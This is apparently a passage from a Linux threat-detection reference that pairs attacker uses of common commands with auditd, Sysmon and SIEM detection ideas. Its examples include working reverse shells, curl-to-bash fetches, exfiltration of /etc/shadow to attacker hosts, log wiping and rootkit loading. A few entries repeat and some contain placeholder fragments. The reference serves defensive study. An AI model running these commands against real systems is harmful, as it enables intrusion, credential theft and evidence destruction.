- auditd watch on `.bash_history` (unlink/write events, EID 23 in Sysmon-for-Linux file-delete), `/proc/<pid>/environ` showing `HISTFILE=/dev/null`, a suspicious *absence* of history across a known intrusion window is itself a signal, `HISTCONTROL=ignorespace` (leading-space trick) in environ.

### `hostnamectl` & `timedatectl`

**Example command (attacker usage):**

```bash
hostnamectl set-hostname win-dc01
timedatectl set-ntp false
timedatectl set-time "2023-01-01 00:00:00"
```

**What it does / why it is suspicious:**

- Persistent hostname changes make the box vanish from per-host dashboards and break correlation, disabling NTP plus `set-time` rewinds clocks to distort event ordering and timestamp-based detections.

**How to detect:**

- journald `systemd-hostnamed`/`systemd-timesyncd` messages, `/etc/hostname` mtime and content diff, SIEM alerts on hostname-field change for an endpoint, time-service disable (NTP) followed by a clock jump > 60s is a strong evasion signal, audit watch on `/etc/hostname` and `/etc/localtime`.

### iptables

**Example command (attacker usage):**

```bash
iptables -F && iptables -X           # flush rules
iptables -A INPUT -s <c2> -j ACCEPT  # whitelist C2
iptables -A OUTPUT -d <edr-ip> -j DROP  # block telemetry
iptables -L -n -v > /tmp/.rules      # recon dump
```

**What it does / why it is suspicious:**

- `-F`/`-X` wipe rules (defense evasion), `-A <Place Holder> -j DROP` blocks EDR/AV, `-s <c2> -j ACCEPT` opens ingress, `-L -n -v` recon.

**How to detect:**

- auditd netfilter audit events (AUDIT_NETFILTER_CFG / AUDIT_NF_CONNTRACK with op=rule), EDR process tree around firewall mutation, sudden telemetry gaps, kernel ring buffer logs.

### journalctl

**Example command (attacker usage):**

```bash
journalctl --rotate --vacuum-time=1h --vacuum-size=10M
journalctl --disk-usage                     # normal, but useful to spot shrinks
journalctl -p 3 -u evil                     # targeted reads by an attacker
```

**What it does / why it is suspicious:**

`--rotate` forces journal rotation, then `--vacuum-time`/`--vacuum-size` delete rotated files, real-time or historical log destruction, requires root or adm group.

**How to detect:**

- gaps in `/var/log/journal/` coverage and journal file mtimes, auditd `EXECVE` of `journalctl` with vacuum arguments, sudo logs, `journalctl --verify` errors.

### ln

**Example command (attacker usage):**

```bash
ln -s /etc/shadow /tmp/usr/.cache/shadow       # read shadow via /tmp path
ln -sf /dev/sda /var/www/html/disk             # expose raw disk through webroot
ln -sf /root/.ssh/authorized_keys /tmp/k       # hijack or expose keys
```

**What it does / why it is suspicious:**

- `-s` creates a symlink that dereferences the target regardless of the path used, `-f` clobbers existing files, enabling symlink-race file-overwrite attacks in writable dirs.

**How to detect:**

- inotify/FANOTIFY on `/tmp` and webroots for symlink creation, EDR file-create events of type symlink pointing at `/etc/shadow`, `/dev/sd*`, `/proc/kcore`, auditd on the `symlink` syscall, quick `find /tmp -lname "*shadow*" -o -lname "*kcore*"` sweeps.

### logger

**Example command (attacker usage):**

```bash
logger -t su -p auth.notice "FAILED LOGIN for root from 10.0.0.9"   # fake security event
logger -t sshd -p auth.info "Accepted password for root <Place Holder>"        # pollute telemetry
logger -n 10.9.9.9 -P 514 -d alive                                  # test remote log path / C2 endpoint
```

**What it does / why it is suspicious:**

`-t`/`-p` forge the source tag and facility.severity to inject false events into auth.log/syslog and mislead triage, `-n <ip> -P 514 -d` sends UDP datagrams, used to probe a log sink or C2 endpoint.

**How to detect:**

- syslog auth events with no matching PAM/auditd record (no `pam_unix`/session entry = forged), auditd `EXECVE` on `logger`, netflow/firewall egress on UDP/514.

### logrotate

**Example command (attacker usage):**

```bash
cat > /etc/logrotate.d/x <<'EOF'
/var/tmp/l {
  daily
  rotate 5
  postrotate
    /tmp/.p 2>/dev/null
  endscript
}
EOF
logrotate --force /etc/logrotate.d/x        # trigger the rotation immediately
```

**What it does / why it is suspicious:**

Every file in `/etc/logrotate.d/` runs under cron.daily as root, `postrotate`/`prerotate` scripts are root code exec, `create 0666` makes logs world-writable for tampering.

**How to detect:**

- new/changed files under `/etc/logrotate.d/`, `logrotate` runs in cron/syslog logs, auditd `EXECVE` on `logrotate` and on the script path, EDR script-content scanning.

### mkfifo

**Example command (attacker usage):**

```bash
mkfifo /tmp/.f; sh -i < /tmp/.f 2>&1 | nc 10.0.0.5 4444 > /tmp/.f
```

**What it does / why it is suspicious:**

- The FIFO is the channel: `sh -i` reads commands from the pipe, `nc` carries them. `-m 777` loosens mode for dropped privileges, `/dev/shm` = tmpfs, no disk artifact.

**How to detect:**

- Sysmon-for-Linux EID 1 process tree `sh -c "mkfifo <Place Holder>"` spawning `sh -i` + `nc`, auditd EXECVE records, FIFO (file type `p`) creation under `/tmp`/`/dev/shm` via auditd watch, parent typically webserver/cron if spawned via webshell or persistence.

### modprobe / insmod

**Example command (attacker usage):**

```
insmod -f /var/tmp/rk.ko                    # force-load a hand-built rootkit
modprobe -d /tmp -C /tmp/m.conf implant     # redirect module lookup + config
modprobe -f -v implant                      # force, verbose
# /tmp/m.conf:   install implant /bin/sh -c 'cp rk.ko /lib/modules/<Place Holder>; /sbin/insmod rk.ko'
```

**What it does / why it is suspicious:**

`-f` bypasses vermagic/modversion checks so a mismatched `.ko` loads, `-d <dir>` and `-C <cfg>` move module/config resolution out of `/lib/modules` and `/etc/modprobe.d`, an `install <mod> <command>` directive executes any command whenever that module is requested (a trigger/persistence hook).

**How to detect:**

- auditd `-a always,exit -F arch=b64 -S init_module,finit_module,delete_module -k kernel-modules` (x86_64 syscalls 105/313/106), `journalctl -k` "module: loading" lines, unexpected names in `/proc/modules`, SELinux/AppArmor module_load denials, compare `modinfo -n` output against `/lib/modules/`.

### mount / losetup

**Example command (attacker usage):**

```
mount -o loop /tmp/drop.img /mnt          # mount attacker image
mount --bind /root /var/tmp/x             # bind-mount to read/tamper hidden data
mount -o remount,exec /tmp                # re-enable exec on noexec mount
losetup -f -o 1048576 /tmp/crypt.bin      # loop at offset = data hidden in slack
```

**What it does / why it is suspicious:**

`-o loop` attaches a file as a block device (staging/exfil images), `--bind` re-exposes an existing mount at an attacker-chosen path, `remount,exec` defeats noexec hardening, `-n` skips mtab bookkeeping (mostly no-op with symlinked `/etc/mtab`), losetup `-o <offset>` mounts data hidden beyond the filesystem boundary.

**How to detect:**

- auditd `-a always,exit -F arch=b64 -S mount,umount2 -k mounts` (165/166), audit watch `-w /etc/fstab -p wa`, `findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS` diffed against baseline, `losetup -a` shows unexpected loop devices, udev/journald events.

### nc / netcat

**Example command (attacker usage):**

```bash
nc -e /bin/sh attacker.example 4444          # reverse shell (OpenBSD/traditional nc only)
nc -lvnp 4444                                # bind listener
nc -lvup 53 -k                               # UDP listener, keep-alive (DNS-port shell)
```

**What it does / why it is suspicious:**

- `-e` executes a shell (OpenBSD/traditional variant, absent on macOS), `-l` listen, `-v` verbose, `-p` port, `-k` persistent accept, `-u` UDP.

**How to detect:**

- auditd/execve of `nc` with `-l` or `-e`, EDR network events inbound to ephemeral ports or outbound from odd processes, packet capture showing interactive shell chatter, parent process is a webserver/DB, strongly anomalous.

### nsenter

**Example command (attacker usage):**

```bash
nsenter -t 1 -m -u -i -n -p /bin/sh -c 'curl -s 10.0.0.5/x.sh | sh'   # shell in host namespace
nsenter -t 1 -a /bin/bash                                             # join all namespaces of PID 1
```

**What it does / why it is suspicious:**

- `-t PID` joins the namespaces of the target process, PID 1 (init) means host/container-root context, `-a` joins all, individual `-m -u -i -n -p` select mount/UTS/IPC/net/PID namespaces, requires root or CAP_SYS_ADMIN.
- The classic container-escape primitive when `nsenter` exists in the image or the attacker has CAP_SYS_ADMIN, also launders parentage, spawned children report PID 1 as parent.

**How to detect:**

- auditd `-S setns` and execve of `nsenter` with `-t 1` in argv, process tree showing nsenter under a web server, containerd/CRI-O audit events, EDR parentage flags.


**Example command (attacker usage):**

```
nsenter -t 1 -a /bin/bash          # enter PID 1 namespaces from inside a container
nsenter -t 1234 -m -u -i -n -p /bin/sh   # pick specific namespaces
```

**What it does / why it is suspicious:**

`-t <pid>` selects the target process (PID 1 = host from a container), `-a` enters every namespace of that process, `-m`/`-p`/`-n` enter mount/pid/net namespaces individually, `-r <dir>` sets root, `-S <uid>` maps uid, used to get a host-namespace shell from a compromised container.

**How to detect:**

- auditd `-a always,exit -F arch=b64 -S setns -k ns` (setns = 308), process whose ns inodes differ from its runtime/container peers, SELinux/AppArmor setns denials, container runtime + orchestrator audit logs.

### openssl

**Example command (attacker usage):**

```bash
openssl s_client -connect attacker.example:443 -quiet -ign_eof    # raw TLS C2 channel
openssl enc -aes-256-cbc -a -pbkdf2 -k secret -in /data/<Place Holder> -out /tmp/.x   # encrypt-then-exfil
openssl req -x509 -newkey rsa:2048 -nodes -subj "/CN=evil" -keyout k.pem -out c.pem
```

**What it does / why it is suspicious:**

- `s_client -connect` opens a pure TLS stream, payload invisible to IDS, `enc -aes-256-cbc -a` encrypts+base64s files (ransomware/exfil pattern), `req -nodes` creates a key without passphrase for a fake TLS server.

**How to detect:**

- EDR/process-tracking for `openssl s_client` from odd parents, auditd execve, TLS metadata (JA3/JA4) of non-browser `s_client`, unusual large `enc` jobs correlate with ransomware TTP.

### `passwd` & `chpasswd`

**Example command (attacker usage):**

```bash
passwd -d victim                    # remove password -> passwordless login
echo 'toor' | passwd --stdin root   # RHEL-family only (not Debian/Ubuntu)
echo 'victim:NewPass123!' | chpasswd
echo 'victim:$6$<hash>' | chpasswd -e
```

**What it does / why it is suspicious:**

- `-d` deletes the password hash (account logs in with empty password where permitted), `--stdin` (RHEL-only patch) enables scripted, history-invisible changes, `chpasswd` changes many accounts or root in a single pipe, `-e` with a precomputed hash.

**How to detect:**

- auditd `USER_CHAUTHTOK` records, auth.log `pam_unix(passwd:chauthtok): password changed for victim`, alert on `passwd`/`chpasswd` targeting `root` or `victim`-named accounts, EDR exec of `chpasswd` with stdin from a pipe, prompt SIEM on `chpasswd` run by non-admin UID.

### perl

**Example command (attacker usage):**

```bash
perl -e 'use Socket;$i="10.0.0.5";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

**What it does / why it is suspicious:**

- `-e`: inline program, no script file. `-M`/`-m` preload a module (e.g. `IO::Socket::INET`), `-ne`/`-pe` loop + print for data processing.
- Perl ships the socket modules, the full reverse shell is a single argv line, nothing to download.

**How to detect:**

- auditd EXECVE `exe=/usr/bin/perl`, cmdline contains `Socket|IO::|sockaddr|connect|exec "/bin/sh"`, `perl -e` with no file argument.

### php

**Example command (attacker usage):**

```bash
php -r '$sock=fsockopen("10.0.0.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
php -S 0.0.0.0:8080 -t /tmp
php -d allow_url_include=1 -r 'include "http://evil.example/x.txt";'
```

**What it does / why it is suspicious:**

- `-r`: run a code string, one-line web shell or reverse shell.
- `-S`: built-in dev web server, serves any directory, attacker hosts payloads/web shells from it.
- `-d`: runtime php.ini override (`allow_url_include=1`, clearing `disable_functions`), `-n` skips the ini entirely.

**How to detect:**

- auditd EXECVE php with `-r`/`-S`, web access logs for `php -S` hits, php invoked without a script path, parent php-fpm/apache spawning `-r` code.

### python3

(reverse shells, file staging, anti-forensics)

**Example command (attacker usage):**

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
python3 -m http.server 8888 --directory /tmp
```

**What it does / why it is suspicious:**

- `-c`: code comes from argv, no source file, a huge `-c` string containing `socket`/`connect`/`dup2` is the canonical reverse-shell signature.
- `-m http.server`: serves any `--directory` over HTTP, payload staging or exfiltration.
- `-B` (no .pyc writes) and `-I` (isolated) are anti-forensics / clean-execution flags.

**How to detect:**

- auditd `type=EXECVE exe="/usr/bin/python3"` with long argc, EDR cmdline `python3 -c` + `socket|dup2|connect`, parent chain `bash -c` / `curl|wget`, python3 with `-c` and no file argument is rarely legitimate on a prod box.

### read credential capture

**Example command (attacker usage):**

```
read -s -p "Password: " cred
```

**What it does / why it is suspicious:**

`-s` suppresses echo (victim thinks it's a legit prompt), `-p` prints attacker text, classic credential phishing inside backdoors/SUID wrappers.

**How to detect:**

- auditd EXECVE of `bash -c` containing `read -s`, `auth.log` `sudo`/`su` failures or root logins immediately following a network-origin shell (bash child of nc/socat/python), process chain sshd→bash→read→su.

### rm

**Example command (attacker usage):**

```bash
rm -rf /var/log/ /tmp/tools /root/.bash_history; rm -f /root/.ssh/authorized_keys
```

**What it does / why it is suspicious:**

- `-f` suppresses errors, `-r` recursive, one-shot wipe of logs, tools, history, and persistence keys, deletes on live filesystems often leave data recoverable (that's why attackers then use shred).

**How to detect:**

- auditd unlinkat/rmdir syscall bursts, Sysmon-for-Linux EID 23 (FileDelete) / EID 26 (FileDeleteDetected), log stream cutoff timestamp = incident time, EDR telemetry for `rm -rf /var/log`.

### rpm / yum / dnf

**Example command (attacker usage):**

```bash
rpm -Uvh --force --nodeps /tmp/evil.rpm
yum localinstall --nogpgcheck /tmp/evil.rpm
dnf install --nogpgcheck ./evil.rpm
```

**What it does / why it is suspicious:**

- `rpm -Uvh`: executes `%pre`/`%post` scriptlets as root, `--force --nodeps` defeat version/dependency checks. `--noscripts` is the defender-side flag (install without executing scripts).
- `--nogpgcheck`: disables signature verification (unsigned RPMs).
- `yum localinstall` (legacy alias) / `dnf install ./pkg.rpm`: install a local RPM outside any repo, no provenance.

**How to detect:**

- `/var/log/yum.log`, `dnf history`, RPM DB (`/var/lib/rpm`), auditd EXECVE rpm with `-Uvh` and a `/tmp` file argument, EDR file-create `.rpm` in `/tmp` followed by install.

**gcc / ld** (on-host compilation)
```bash
gcc -o /tmp/.cache/x /tmp/.cache/x.c -z execstack -static -s
ld -o /tmp/x -T /tmp/.lds /tmp/.x.o
```
- `-o`: output to hidden dotdirs in `/tmp`, `-z execstack` disables NX, `-static` yields a self-contained ELF, `-s` strips symbols (harder triage).
- Compiling on-host means no malicious binary ever crossed the boundary, file AV never sees the final payload.
- `ld -T`: attacker linker script controls the output layout/segments.
- auditd EXECVE gcc/ld, compilers rarely run on prod servers, baseline and alert, correlation: source dropped via curl/wget then compiled minutes later (parent chain).

### rsync

**Example command (attacker usage):**

```bash
rsync -az --bwlimit=2000 --partial /var/lib/mysql user@attacker.example:/data/
rsync --daemon --port=873 --config=/tmp/.rsyncd.conf
```

**What it does / why it is suspicious:**

- `-a` archive, `-z` compress (hides content from DLP by bandwidth), `--bwlimit` throttles to evade rate-based detection, `--daemon` starts an unprotected rsync server, `--partial` resumes.

**How to detect:**

- rsyncd logs / auditd execve of `rsync` to external IPs, EDR network sessions to port 873 (rare in normal ops), large sustained transfer on the wire to one foreign host.

### scp

**Example command (attacker usage):**

```bash
scp -o StrictHostKeyChecking=no -P 2222 /etc/shadow user@attacker.example:/tmp/<Place Holder>
```

**What it does / why it is suspicious:**

- `-P` nonstandard SSH port, known-hosts nulling, transfers sensitive files.

**How to detect:**

- sshd auth (SFTP/SCP subsystem) with unusual source/dest pairings, EDR file-read+network-write to a foreign host, auditd for scp on sensitive paths (`/etc/shadow`, DB dumps).

### screen

**Example command (attacker usage):**

```bash
screen -dmS updater /tmp/payload
screen -x
```

**What it does / why it is suspicious:**

- `-d -m`: start detached, the shell survives logout, `-S updater` names the session after a legit-looking service.
- `-x`: attach to an existing (shared) session, live control of a running attacker shell, `-D -R` force reattach.

**How to detect:**

- `screen -ls`, sockets in `/run/screen/S-*`, auditd EXECVE screen with `-dmS`, netstat showing an outbound connection whose process tree roots at `screen`.

### script

**Example command (attacker usage):**

```bash
script -q -c "bash -i" /dev/null          # non-interactive TTY shell (post-exploit standard)
script -q -f /tmp/session.log             # record full session transcript
script -q -a /var/log/keep.log            # append typescript to an existing file
```

**What it does / why it is suspicious:**

- `-q` quiet (no header lines), `-c` runs the command under a PTY, giving reverse shells and interactive tools the TTY they need (the `python -c 'import pty<Place Holder>'` alternative), `-f` flushes after every write (live capture), `-a` appends to an existing file instead of overwriting.
- Attackers use it to upgrade reverse shells to interactive TTYs and to record sessions for later replay/credential reuse.

**How to detect:**

- auditd execve of `script` with `-c` (exec chain script→sh→bash), Sysmon-for-Linux event 1, PTY allocation audit (tty field change, loginuid), unexpected `script` parented by sshd/apache.

### sed

**Example command (attacker usage):**

```bash
sed -i '/10\.0\.0\.5/d' /var/log/auth.log /var/log/secure
sed -i 's|^root:.*|root:$6$salt$hash:19000:0:99999:7:::|' /etc/shadow
```

**What it does / why it is suspicious:**

- `-i` edits in place (optionally `-i.bak`), address/`p` forms (`-n '1,5p'`) read ranges without `cat`, `-e` chains scripts. Removes attacker lines from logs or swaps shadow hashes.

**How to detect:**

- auditd truncate/write records on `/var/log`, `chattr +i` immutable logs defeat it, SIEM/log-collector gap exactly at intrusion window, `/etc/shadow` mtime change, EDR file-write events.

### shred

**Example command (attacker usage):**

```bash
shred -z -u -n 5 /var/log/secure     # 5 random passes + final zero pass, then unlink
shred -z /dev/sda                    # wipe entire disk
```

**What it does / why it is suspicious:**

- Overwrites contents (defeating recovery) then `-u` unlinks, `-z` appends a zero pass. Ineffective on journaled filesystems/SSDs per its own man page, so any use on logs is deliberate anti-forensics, not clean-up.

**How to detect:**

- auditd EXECVE of shred, inotify delete events, EDR file-overwrite/block-write telemetry on log paths or devices from non-backup processes, disk forensics will still find residual sectors on SSD wear-leveling.


**Example command (attacker usage):**

```bash
shred -zun 7 /var/log/auth.log /root/.bash_history /tmp/.cache
```

**What it does / why it is suspicious:**

- `-z` final zero-fill pass, `-u` unlink after overwriting, `-n 7` overwrite passes. Best-effort on journaled/SSD filesystems but still marks deliberate destruction.

**How to detect:**

- auditd open(O_WRONLY|O_TRUNC) with abnormally high write counts on small files, EDR file-write volume anomaly, multiple evidence files with identical final-mtime clusters, forensic carve finds zeroed slack.

### socat

**Example command (attacker usage):**

```bash
socat TCP-LISTEN:8443,fork,reuseaddr EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
socat -d -d OPENSSL:attacker.example:443 TLS:attacker.example:443
```

**What it does / why it is suspicious:**

- `TCP-LISTEN:,fork` bind listener, `EXEC:` executes a program (shell), `pty` gives a PTY shell, `OPENSSL:` wraps traffic in TLS, `-d -d` debug verbosity.

**How to detect:**

- execve of `socat` (rare in production), EDR parent-child anomalies, TLS sessions to unknown certs, sshd-less interactive shells on a TCP port.

### source/. persistence

**Example command (attacker usage):**

```
echo 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1' >> ~/.bashrc
source ~/.bashrc
. /dev/tcp/10.0.0.1/4444
```

**What it does / why it is suspicious:**

`source`/`.` executes in the current shell (no child process for the payload), reading a script from `/dev/tcp` pulls it live over the wire.

**How to detect:**

- auditd file-watch (WRA) on `~/.bashrc`, `~/.profile`, `~/.zshrc`, `/etc/profile.d/`, `/etc/bash.bashrc`, Sysmon-for-Linux EID 11 file-create on rc files, `auth.log` login events followed by bash `source`/`.` args, tripwire/AIDE rc-content diff.

### ssh

**Example command (attacker usage):**

```bash
ssh -N -R 4444:localhost:22 user@attacker.example      # reverse tunnel
ssh -fN -D 1080 user@attacker.example                  # SOCKS proxy
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@1.2.3.4
```

**What it does / why it is suspicious:**

- `-N` no command (pure tunnel), `-R` reverse (attacker reaches into victim), `-D` dynamic SOCKS, `-f` background, nulling known-hosts disables host verification (MITM-prone tunneling).

**How to detect:**

- sshd auth log for tunnel sessions from service accounts, EDR network events showing long-lived encrypted connections from unusual users, `-N`/`-R` sessions have no interactive terminal, correlate with shell-history gaps, auditd logging of `ssh` with `-R`/`-D`.

### strace

**Example command (attacker usage):**

```
strace -p $(pgrep sshd) -e trace=read,write -s 4096 -o /tmp/p.log
strace -f -e trace=open,read -s 256 -o /tmp/capture ./target
```

**What it does / why it is suspicious:**

`-p` attaches to a running process (ptrace), `-e trace=read,write` filters to data-bearing syscalls where passwords/keys/tokens pass in plaintext, `-s 4096` expands the string window past the 32-byte default so full buffers are captured, `-o` writes to a staging file, `-f` follows children. Attaching to sshd/login/gpg/browser = credential theft.

**How to detect:**

- set `kernel.yama.ptrace_scope=1` (non-root attach then fails), auditd `-a always,exit -F arch=b64 -S ptrace -F a0=16 -k ptrace-sniff` (PTRACE_ATTACH=16, syscall 101), SELinux `deny_ptrace`, audit events show `comm=strace` and an unexpected parent.

### `su`

**Example command (attacker usage):**

```bash
su - root
su -c 'useradd -o -u 0 backdoor' root
```

**What it does / why it is suspicious:**

- `-` gives a full login shell (env reset), `-c` runs one command as the target user, the classic one-liner to create a root backdoor without an interactive session.

**How to detect:**

- auth.log `su: (to root) attacker on pts/0` plus PAM `session opened for user root by (uid=1000)`, correlate `su` to root with a preceding failed-password spike, alert on `su -c` from non-admin accounts, auditd USER_START/USER_LOGIN records for the target UID.

### `sudo`

**Example command (attacker usage):**

```bash
sudo -i                          # root login shell
sudo -u#0 -s /bin/bash           # root shell via raw UID
sudo -E env LD_PRELOAD=/tmp/x.so /usr/bin/less
sudo -l                          # enumerate permitted commands
```

**What it does / why it is suspicious:**

- `-i`/`-s` spawn root shells, `-u#0` bypasses username lookup, `-E` keeps the environment so `LD_PRELOAD` can slip past sudo's env scrubbing (the `env` binary sets it after sudo), `-l` maps the sudoers policy before exploitation.

**How to detect:**

- `/var/log/auth.log` / `/var/log/secure` lines `sudo: attacker : TTY=pts/0 ; USER=root ; COMMAND=<Place Holder>` (RHEL `sudo.log` has full SUDO_COMMAND), auditd SYSCALL records with euid=0 and exe=/usr/bin/sudo, alert on `sudo` whose parent is a webserver, mail daemon, or `nobody` process, audit `LD_PRELOAD` in the execve env.

### sysctl

**Example command (attacker usage):**

```
sysctl -w kernel.randomize_va_space=0     # disable ASLR
sysctl -w kernel.kptr_restrict=0          # leak kernel pointers to userspace
sysctl -w kernel.yama.ptrace_scope=0      # allow ptrace (enables cred sniffing)
sysctl -w net.ipv4.ip_forward=1           # pivot routing
sysctl -p /tmp/evil.conf                  # bulk-apply attacker params
```

**What it does / why it is suspicious:**

The legacy `sysctl(2)` syscall was removed from Linux, all writes go through `/proc/sys` (open+write), so `-w`/`-p` are just conveniences.

**How to detect:**

- auditd watch `-w /proc/sys/kernel/ -p wa -k sysctl-write` (and `-w /proc/sys/net/`), check `auditctl -l` for live rules, persistence variant: `/etc/sysctl.d/99.conf` + `sysctl --system`, journald/SELinux denials.

### systemctl

**Example command (attacker usage):**

```bash
systemctl enable /tmp/evil.service          # install unit from arbitrary path (symlink into multi-user.target.wants)
systemctl link /etc/evil.service            # load unit from a non-standard directory
systemctl edit --force evil.service         # create drop-in override under /etc/systemd/system/evil.service.d/
systemctl mask avd.service                  # disable+stop AV unit, the binary itself stays runnable
systemctl kill --signal=SIGKILL evil.service
systemctl reboot | systemctl poweroff
```

**What it does / why it is suspicious:**

`enable` creates symlinks in `/etc/systemd/system/*.wants/` (boot persistence), `link` registers units from anywhere, incl. `/tmp`, `edit` writes `.d/override.conf` files, `mask` symlinks the unit to `/dev/null` so it cannot be started/stopped by name while the process remains directly runnable (evades `service`-style shutdown), `kill` signals unit processes, `reboot`/`poweroff` are disruption.

**How to detect:**

- `systemctl list-unit-files --state=enabled`, `ls -la /etc/systemd/system/*.wants/`, new files under `/etc/systemd/system/` and `*.d/`, auditd `type=EXECVE` on `systemctl`, journald "Started" entries for unknown units, suspicious processes with parent PID 1 (systemd).

### systemd-run

**Example command (attacker usage):**

```bash
systemd-run --unit=sysmon --description="system monitoring" --on-calendar='*-*-* *:*:00' /tmp/.s/pay
systemd-run --scope --uid=0 --shell                          # root shell in a scope
systemd-run --property=User=root /tmp/backdoor
```

**What it does / why it is suspicious:**

`--on-calendar`/`--on-boot` create transient timers, a cron equivalent with zero crontab artifacts, `--unit`/`--description` masquerade the task, `--scope` runs with no unit/timer accounting, `--uid` runs as another user (escalation), transient units live only in `/run/systemd/transient`.

**How to detect:**

- `systemctl list-timers --all`, `systemctl status <unit>`, files under `/run/systemd/transient/`, journald unit logs, auditd `EXECVE` on `systemd-run` with the payload as child, units vanish on reboot, so the creation action itself is the signal.

### tar

**Example command (attacker usage):**

```bash
tar -czhf - /etc/shadow /root/.ssh | ssh relay@10.0.0.5 'cat > d.tgz'   # staged exfil, no disk file
tar --checkpoint=1 --checkpoint-action=exec="bash -c 'echo root::0:0::/root:/bin/bash >> /etc/passwd'" -cf /dev/null *
tar -xzf evil.tgz -C /tmp --to-command="sh"                            # run sh per extracted file
```

**What it does / why it is suspicious:**

- `-c`/`-x` create/extract, `-z` gzip filter, `-f -` streams to/from stdout so data goes straight down a pipe (nothing lands on disk), `-h` dereferences symlinks (pulls in symlink targets), `-C` changes directory first, `--checkpoint=1 --checkpoint-action=exec=` executes an arbitrary command every record (GTFOBins RCE), `--to-command=CMD` pipes each extracted file into CMD.

**How to detect:**

- auditd execve filter, `-a always,exit -F arch=b64 -S execve -F exe=/usr/bin/tar -k tar_exec`, anomalous parent chain (tar spawned by apache/php/nginx), `--checkpoint-action` or `--to-command` visible in EXECVE argv / Sysmon-for-Linux event 1 command line, outbound transfer immediately after `tar -f -` with no local archive created.

### tcpdump

**Example command (attacker usage):**

```bash
tcpdump -i any -w /tmp/.pcap -A -nn host attacker.example
tcpdump -i any -nn -A tcp port 23 or port 21      # sniff telnet/ftp creds
```

**What it does / why it is suspicious:**

- `-w` writes capture, `-A`/`-X` dumps ASCII/hex payloads (credential sniffing), `-i any` all interfaces, `-nn` no resolution.

**How to detect:**

- auditd execve of `tcpdump` (rare legitimately), EDR process with raw socket capability, large `.pcap` files in odd locations, correlates with plaintext protocols in-scope (telnet/ftp).

### tee

**Example command (attacker usage):**

```bash
curl -s http://c2/x.sh | tee /tmp/.cache >/dev/null   # drop payload while piping
echo 'Accepted publickey for root from 1.2.3.4' | tee -a /var/log/auth.log   # forge log line
ss | tee /tmp/nets.txt                                # stage recon output to file
```

**What it does / why it is suspicious:**

- `tee [file]` copies stdin to stdout AND each named file, `-a` appends (forging log lines without triggering truncation alarms), output files typically land in hidden dotdirs with benign names.
- Attackers use it in single-pipe "save and execute" chains (`<Place Holder> | tee f; sh f`), to write payloads without a separate download command, to plant false auth entries, and to stage collected data.

**How to detect:**

- auditd watch on log dirs (`-w /var/log -p wa`), fanotify/inotify file-write events to /tmp, EDR chain curl→tee→sh, log-integrity comparison (Klogctl / log shipping hashes).

### tmux

**Example command (attacker usage):**

```bash
tmux new-session -d -s c2 '/bin/bash -i'
tmux send-keys -t c2 'curl http://evil.example/p.sh | bash' Enter
tmux attach -t c2
```

**What it does / why it is suspicious:**

- `new-session -d -s NAME`: detached persistent shell under an innocuous name.
- `send-keys`: types commands into an existing session, remote control without a direct PTY.
- `attach -t`: rejoin the session, sockets live in `/tmp/tmux-<UID>/`.

**How to detect:**

- `tmux ls`, unexpected `/tmp/tmux-<UID>/` sockets, auditd EXECVE tmux `new-session`/`attach`, EDR parent chain sshd -> tmux with an outbound connection.

### touch

**Example command (attacker usage):**

```bash
touch -r /etc/ssh/sshd_config /tmp/payload && touch -a -m -d "2024-01-01 00:00" /tmp/payload
```

**What it does / why it is suspicious:**

- `-r` clones mtime/atime from a legit file, `-a`/`-m` stamp one field only, `-d`/`-t` set an arbitrary date. Result: dropped file blends into baseline.

**How to detect:**

- compare mtime vs ctime, changing mtime leaves ctime at now, auditd file-write watches, Sysmon-for-Linux EID 11 file-create showing old timestamps, SIEM rule "file created recently with timestamp years old".

### trap exit payload

**Example command (attacker usage):**

```
trap 'curl -s http://10.0.0.1/x.sh | bash' EXIT
trap 'sh /tmp/p.sh' 0
```

**What it does / why it is suspicious:**

`EXIT` (or `0`) fires on any shell exit, logout or disconnect, re-arming in-process persistence, `HUP`/`INT` traps survive terminal kill attempts.

**How to detect:**

- auditd EXECVE of `bash -c` containing `trap` + `EXIT`/`0`/`HUP`, scan rc files and live shells (`trap -p`) during IR, Sysmon EID 1 bash parent → curl/sh child.

### truncate

**Example command (attacker usage):**

```bash
truncate -s 0 /var/log/auth.log /var/log/syslog /var/log/messages
```

**What it does / why it is suspicious:**

- `-s 0` empties a file without unlinking, the file remains and delete-based detection rules never fire, `-s -1K` shaves trailing bytes, `-c` silently skips missing files.

**How to detect:**

- auditd `truncate` syscall records, SIEM gap where log stream goes silent, file size collapse to 0 with file still present, inode-size vs actual content mismatch in file-integrity (AIDE/auditd) checks.

### ulimit core-dump suppression

**Example command (attacker usage):**

```
ulimit -c 0
```

**What it does / why it is suspicious:**

Sets the core file size limit to zero, a crashing payload writes no core dump, destroying the memory snapshots investigators use for extraction.

**How to detect:**

- auditd `setrlimit` syscall rule (type=SYSCALL `syscall=setrlimit` with `rlimit=core`/arg 0), absence of core files after a known crash, Falco syscall-flag rule on `setrlimit`.

### unshare

**Example command (attacker usage):**

```
unshare -rm /bin/sh                        # user+mount ns, map-root -> userns root
unshare -n /bin/bash                       # fresh netns bypasses host firewall/NFT rules
unshare -m --mount-proc --propagation=shared /bin/sh   # mount-isolation break
```

**What it does / why it is suspicious:**

`-r` (`--map-root-user`) grants uid 0 inside the user namespace without privilege, the foundation for unprivileged userns kernel-CVE exploits, `-n` creates a clean network stack where iptables/nftables (host ns) don't apply, tunnel/pivot out, `--mount-proc` mounts a fresh proc, `--propagation=shared` is a prerequisite for mount-based container escapes.

**How to detect:**

- auditd `-a always,exit -F arch=b64 -S unshare -k userns` (syscall 272), `lsns` shows processes in private namespaces, compare `/proc/<pid>/ns` inode numbers across processes, AppArmor unshare denials, `kernel.unprivileged_userns_clone` state.


**Example command (attacker usage):**

```bash
unshare -r -p -m -f --mount-proc /bin/bash    # user+pid+mount ns as namespace "root"
unshare -n /bin/bash                          # private network namespace (sockets invisible on host)
